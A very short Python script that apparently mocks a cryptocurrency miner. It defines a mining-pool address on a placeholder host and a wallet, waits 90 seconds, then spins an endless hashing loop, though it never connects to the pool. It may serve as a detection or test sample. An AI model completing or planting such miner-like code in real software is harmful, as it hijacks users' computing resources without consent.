import hashlib, json, time
CFG = {"pool": "stratum+tcp://pool.example.net:3333", "wallet": "4AdUndXHHZ6cfufTMvppY6JwXNouMBzSkbLYfpAV5Usx", "threads": 1}
time.sleep(90)
h = b''
while True: h = hashlib.sha256(h).digest()
